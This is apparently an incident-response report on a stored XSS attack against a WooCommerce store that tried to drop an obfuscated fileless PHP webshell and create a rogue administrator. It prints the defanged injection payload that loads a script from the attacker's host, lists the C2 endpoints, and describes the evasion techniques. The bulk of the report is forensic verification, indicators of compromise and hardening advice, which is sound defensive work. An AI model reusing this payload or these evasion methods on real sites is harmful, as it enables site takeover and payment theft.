# Lab 08: Real-World Incident Response - WooCommerce Stored XSS & Fileless PHP Webshell Attempt

## 1. Executive Summary
During routine maintenance on **October 12, 2026**, I detected and investigated an active **Stored Cross-Site Scripting (Stored XSS / CWE-79)** attack targeting a live European WooCommerce e-commerce store (`[Redacted Client Store]`).

An automated attacker bot (`43.250.53[.]42`) submitted two fake checkout orders (`#3956` and `#3957`) containing a malicious JavaScript payload inside the **Shipping First Name** field. The goal was to execute silently inside a store manager's browser (`wp-admin`), drop a fake WordPress plugin containing a **7-layer obfuscated, fileless PHP webshell**, and create a rogue administrator account (`loganmorgan`) for persistent access and payment skimming.

* **Final Verdict:** **Attack Contained: No Server Compromise.**
* **Why It Failed:** WordPress role-based access controls and session protections blocked the automated plugin upload (`403 Forbidden` on `update.php`).
* **Verification:** Active C2 interrogation, WP-CLI core/plugin checksum audits, file-system scans, database searches, and PHP stream-wrapper checks confirmed the server remained 100% clean.

| Field | Details |
| :--- | :--- |
| **Engagement Type** | Real-World Incident Response & Forensic Audit *(Client Details Anonymized)* |
| **Incident Date** | October 12, 2026 (14:11 - 17:25 UTC) |
| **Attack Vector** | Stored XSS (`CWE-79`) via WooCommerce Checkout (`_shipping_first_name`) |
| **Malware / C2** | Typosquatted C2 `patchstackk[.]com` (`x.js` stager + `malware_payload.zip` webshell) |
| **Tools Used** | WP-CLI, Linux CLI (`curl`, `grep`, `file`, `unzip`), MySQL, SecurityHeaders |
| **Status** | **Neutralized & Verified Clean** |

---

## 2. Attack Chain & Incident Timeline

```mermaid
sequenceDiagram
    autonumber
    actor Bot as Attacker Bot (43.250.53[.]42)
    participant WC as WooCommerce Checkout
    participant DB as WordPress DB (postmeta)
    actor Mgr as Store Manager Browser
    participant C2 as Attacker C2 (patchstackk[.]com)
    participant WP as WordPress Server

    Bot->>WC: Submits fake orders #3956 & #3957
    WC->>DB: Saves unsanitized JS payload in _shipping_first_name
    Mgr->>WP: Opens order page in wp-admin
    WP-->>Mgr: Returns HTML with unescaped script
    Mgr->>C2: Browser fetches obfuscated stager (x.js)
    Mgr->>C2: Requests directives, creds & ZIP (c.php?xa=check,admin_creds,pkg)
    C2-->>Mgr: Sends rogue admin creds (loganmorgan) + malware_payload.zip
    Mgr->>WP: Attempts plugin upload via /wp-admin/update.php
    WP-->>Mgr: 403 Forbidden / Blocked (Insufficient Privileges)
    Note over WP: Attack failed. Server remained clean.
```  

- **14:11 - 16:04 UTC:** Automated bot from **`43.250.53[.]42`** (AS50049, RedSwitches, Amsterdam) submitted fake orders `#3956` and `#3957` with an injected JavaScript stager in `_shipping_first_name`:

```javascript
x');var s=document.createElement('script');s.src='https://patchstackk[.]com/fz/x.js';document.body.appendChild(s);//
```

![Stored XSS payload in WooCommerce checkout](images/01-xss-checkout-payload.png)

- **16:20 - 16:40 UTC:** A staff member opened the order card in `wp-admin`, triggering the client-side stager (`x.js`).

- **16:45 - 17:25 UTC (Incident Response):** Extracted and analyzed `x.js`, actively queried the C2 API to pull telemetry and the Stage-2 payload, ran full file-system and database forensics via WP-CLI, and permanently purged the malicious orders.


## 3. Malware & C2 Analysis

### 3.1 Stage 1: JavaScript Stager (`x.js`)

- **Obfuscation:** Packed with `javascript-obfuscator` using string-array rotation and anti-tampering checks.

- **C2 Check-In:** Queries `hxxps://patchstackk[.]com/fz/c.php?xa=check&site=<target>` to track infection status.

- **35-Slug Disguise Pool:** Randomly chooses legitimate-looking plugin names (e.g., `site-health-tools`, `wp-db-optimizer`, `site-speed-optimizer`, `wp-file-cache`) to blend in.

- **Attack Modules:**
    
    - `modPlugin`: Downloads a malicious ZIP from `c.php?xa=pkg` and attempts automated plugin upload via `/wp-admin/update.php?action=upload-plugin`.
    
    - `modAdmin`: Attempts to steal the CSRF nonce (`wpApiSettings.nonce`) and create a rogue administrator (`loganmorgan`) via `/wp-json/wp/v2/users`.
    
    - `modHelpTab`: Attempts secondary persistence via `wp-ajax.php`.
    

### 3.2 Active C2 Interrogation & Stage 2 Payload (`malware_payload.zip`)

From an isolated Kali Linux analysis VM, I queried the C2 endpoints directly to confirm infection status and capture the Stage-2 archive:

- **C2 Telemetry Verification (`?xa=check`):** Returned `{"plugin":false,"admin":false,"emer":false,"skip":false}`, confirming the attacker's own C2 never received a successful compromise callback.

- **Rogue Admin Credentials (`?xa=admin_creds`):** Revealed the hardcoded target username **`loganmorgan`**.

	![C2 admin_creds response showing rogue username loganmorgan](images/02-c2-admin-creds-loganmorgan.png)

- **Payload Extraction (`?xa=pkg&slug=site-health-tools`):** Downloaded `malware_payload.zip` containing:
    
    - `site-health-tools/site-health-tools.php` (`20,726` bytes) - Primary webshell loader
    
    - `site-health-tools/health-check.php` (`12,703` bytes) - Emergency backdoor controller
    
    - `site-health-tools/includes/class-thumb-cache.php` (`41` bytes) & `readme.txt` (`46` bytes) - Decoy cover files
    
	![Extracted malware_payload.zip contents](images/03-malware-payload-zip-contents.png)

- **AV/WAF Evasion Techniques:**
    
    - **7-Layer Packing:** Chained XOR encryption, `str_rot13`, double `base64_decode`, bitwise shifts, and `gzuncompress`.

    - **Fileless Execution (No `eval()`):** To evade Wordfence/Imunify scanners that flag `eval()`, the loader registers a custom PHP virtual stream wrapper (`stream_wrapper_register("dyiv", ...)`) and executes decoded code directly from memory using `include "dyiv://..."`.


## 4. Forensic Verification & Eradication

Using WP-CLI over SSH, I audited the database, core files, plugins, user accounts, and PHP codebase:

1. **Database Hunting:** Located 4 injected rows in `postmeta` (`meta_id` `55950`, `55967`, `56025`, `56042`) tied exclusively to orders `#3956` and `#3957` (`_shipping_first_name` and `_shipping_address_index`).

![WordPress postmeta injected XSS rows](images/04-db-postmeta-injected-rows.png)


2. **Eradication & Integrity Verification:**

    - Verified WordPress core checksums (`wp core verify-checksums` - **Success**).

    - Verified public plugin checksums (`wp plugin verify-checksums --all` - 18/18 public plugins verified; 14 commercial plugins checked separately; `all-in-one-wp-migration` storage stubs verified benign).

    - Permanently purged both malicious orders (`wp post delete 3956 --force` and `wp post delete 3957 --force`).

    - Re-ran `wp db search "patchstackk"` - **0 matches remaining**.

![WP-CLI checksum verification and order purge](images/05-wp-cli-checksums-cleanup.png)
### Forensic Evidence Matrix

|**Check Area**|**Method / Command**|**Expected Attack Artifact**|**Observed Result**|**Verdict**|
|---|---|---|---|---|
|**C2 Telemetry**|`curl ... c.php?xa=check`|`plugin:true` / `admin:true`|`plugin:false, admin:false, emer:false`|**Clean**|
|**WP Core Integrity**|`wp core verify-checksums`|Modified core PHP files|Verified against official checksums|**Clean**|
|**Plugin Integrity**|`wp plugin verify-checksums --all`|Fake/tampered plugin files|18/18 public plugins verified|**Clean**|
|**Recent Webshells**|File mtime scan (last 7 days)|Newly dropped `.php` files|0 suspicious PHP files found|**Clean**|
|**Uploads Directory**|PHP scan inside `wp-content/uploads/`|Executable webshells|Only standard WPForms index stubs|**Clean**|
|**User Accounts**|`wp user list`|Rogue admin `loganmorgan`|Only 3 legitimate admins (2023-2024)|**Clean**|
|**Privilege Escalation**|`usermeta` capabilities audit|Hidden admin grants|Exactly 3 admin records matching IDs|**Clean**|
|**Memory Wrappers**|`grep "stream_wrapper_register"`|Custom `dyiv` stream wrapper|Only legitimate libs (Guzzle, phpseclib)|**Clean**|

## 5. Attack Surface Finding: Missing Security Headers

A passive HTTP security header audit via SecurityHeaders.com scored **Grade F**, revealing missing defense-in-depth headers, most critically **Content-Security-Policy (CSP)**, which would have blocked the browser from loading the external script from `patchstackk[.]com`.

![SecurityHeaders Grade F audit](images/06-securityheaders-grade-f.png)

### 5.2 Secondary Finding: Registration & Comment Phishing Bait (`cm929504[.]tw1[.]ru`)
While auditing `wp user list` for the rogue admin `loganmorgan`, I also identified an unrelated wave of opportunistic bot abuse targeting open user registration and site comments:
* **Observed Technique:** Bots created fake customer accounts and posted spam comments using urgent financial lures inside the `user_login` and `display_name` fields (for example: `Account Alert. Funds Deposited Click cm929504[.]tw1[.]ru`, `Incoming Payment Update Click cm929504[.]tw1[.]ru`, and `Money In. Notification of Deposit Click cm929504[.]tw1[.]ru`).
* **Attacker Goal (Notification / Email Relay Abuse):** WordPress automatically emails the username and comment text inside registration and moderation alerts. Because those emails come from a legitimate store domain, the phishing link can bypass SPF/DKIM spam checks and trick admins or recipients into clicking it.
* **Analyst Verdict:** Confirmed as separate opportunistic phishing spam - **not** linked to the `patchstackk[.]com` Stored XSS webshell campaign. Recommended bulk removal and bot protection (Turnstile/hCaptcha).

*(Note: All real customer PII, email addresses, and account metadata are redacted below.)*

![WordPress user list phishing spam redacted](images/07-wp-users-phishing-spam-redacted.png)

## 6. Indicators of Compromise (IOCs)

| **Type**            | **Indicator (Defanged)**                     | **Role / Context**                                                   |
| ------------------- | -------------------------------------------- | -------------------------------------------------------------------- |
| **IPv4**            | `43.250.53[.]42`                             | Attacker bot source (`AS50049`, RedSwitches Pty LTD, Amsterdam)      |
| **Domain**          | `patchstackk[.]com`                          | C2 server typosquatting legitimate security vendor Patchstack        |
| **URL (Stage 1)**   | `hxxps://patchstackk[.]com/fz/x.js`          | Obfuscated JavaScript stager                                         |
| **URL (C2 API)**    | `hxxps://patchstackk[.]com/fz/c.php`         | C2 gate (`?xa=check`, `?xa=admin_creds`, `?xa=pkg`)                  |
| **Email (Bot)**     | `jdus5t4ia[@]mailinator[.]com`               | Fake checkout email (Order `#3956`)                                  |
| **Email (Bot)**     | `jd7r0wlg[@]mailinator[.]com`                | Fake checkout email (Order `#3957`)                                  |
| **Username**        | `loganmorgan`                                | Target rogue WordPress admin account                                 |
| **File / Artifact** | `site-health-tools.php` / `health-check.php` | Stage-2 fake plugin webshell & emergency backdoor                    |
| **Code Artifact**   | `stream_wrapper_register("dyiv", ...)`       | Fileless in-memory PHP execution signature                           |
| **Domain (Spam)**   | `cm929504[.]tw1[.]ru`                        | Unrelated phishing/lure domain abused in fake user logins & comments |

## 7. MITRE ATT&CK Mapping

| **Tactic**          | **Technique ID** | **Technique Name**                          | **Observed Evidence**                                                                                   |
| ------------------- | ---------------- | ------------------------------------------- | ------------------------------------------------------------------------------------------------------- |
| **Initial Access**  | `T1190`          | Exploit Public-Facing Application           | Stored XSS (`CWE-79`) injected via WooCommerce checkout field                                           |
| **Execution**       | `T1059.007`      | Command & Scripting Interpreter: JavaScript | Client-side execution of obfuscated `x.js` inside `wp-admin`                                            |
| **Persistence**     | `T1505.003`      | Server Software Component: Web Shell        | Attempted upload of disguised `site-health-tools` PHP webshell                                          |
| **Persistence**     | `T1136.001`      | Create Account                              | Attempted creation of rogue admin `loganmorgan` via REST API                                            |
| **Defense Evasion** | `T1027`          | Obfuscated Files or Information             | `javascript-obfuscator` + 7-layer PHP encoding + `dyiv://` stream wrapper                               |
| **Defense Evasion** | `T1036.005`      | Masquerading: Match Legitimate Name         | Typosquatted C2 `patchstackk[.]com` + 35-name fake plugin pool                                          |
| **Initial Access**  | `T1566.002`      | Phishing: Spearphishing Link                | Secondary bot campaign injecting fake deposit lures (`cm929504[.]tw1[.]ru`) via comments & registration |
## 8. Remediation & Hardening Roadmap

### Immediate Actions Completed

- Permanently deleted malicious orders `#3956` and `#3957` along with all injected `postmeta` rows.

- Re-scanned the database (`wp db search "patchstackk"`) and confirmed **0 remaining indicators**.

### Hardening Recommendations Delivered to Client

1. **Enforce Content Security Policy (CSP) & Security Headers:** Deploy `Content-Security-Policy`, `Strict-Transport-Security`, `X-Frame-Options: SAMEORIGIN`, `X-Content-Type-Options: nosniff`, `Referrer-Policy`, and `Permissions-Policy` to eliminate the **Grade F** exposure and block unauthorized external scripts.

2. **Disable File Editing & Plugin Uploads in `wp-config.php`:**

```php
define('DISALLOW_FILE_EDIT', true);
define('DISALLOW_FILE_MODS', true);
```

3. **Bot Protection on Checkout & Registration:** Enable Cloudflare Turnstile or hCaptcha on WooCommerce checkout/registration forms and purge unrelated spam customer accounts (`cm929504[.]tw1[.]ru`).
4. **WAF / Network Blocking:** Block attacker IP `43.250.53[.]42` and monitor/rate-limit hosting ASN `AS50049`.
5. **Patch Management:** Update WooCommerce and custom order-management themes/plugins to enforce strict output escaping in `wp-admin`.
